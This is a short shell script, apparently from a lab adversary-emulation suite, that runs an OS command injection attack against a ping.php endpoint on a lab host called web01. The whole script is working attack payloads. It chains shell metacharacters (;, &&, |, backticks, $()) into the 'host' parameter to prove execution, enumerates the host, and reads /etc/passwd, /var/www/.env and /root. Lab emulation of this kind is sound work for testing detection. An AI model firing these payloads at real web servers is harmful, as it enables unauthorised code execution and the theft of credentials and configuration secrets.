#!/bin/sh
# OS command injection smuggled through a web parameter on web01 (T1190): prove execution, then
# enumerate the host and reach for files the attacker wants.
STEP_TOTAL=4; . /lab/attacks/lib.sh
use_ip
step "Testing the ping parameter for command injection"
hit "/ping.php?host=127.0.0.1;id"
hit "/ping.php?host=127.0.0.1%26%26whoami"
step "Trying different metacharacters to confirm it runs"
hit "/ping.php?host=127.0.0.1|uname+-a"
hit "/ping.php?host=%60id%60"
hit "/ping.php?host=%24(whoami)"
step "Enumerating the host through the injection"
for c in "127.0.0.1;hostname" "127.0.0.1;uname+-a" "127.0.0.1;ps+aux" "127.0.0.1;netstat+-tlnp"; do
    hit "/ping.php?host=$c"; nap
done
step "Reading sensitive files through the injection"
for c in "127.0.0.1;cat+/etc/passwd" "127.0.0.1;cat+/var/www/.env" "127.0.0.1;ls+-la+/root"; do
    hit "/ping.php?host=$c"; nap
done
say "command injection complete: code ran and files were read on web01"
done_attack "cmdi finished"
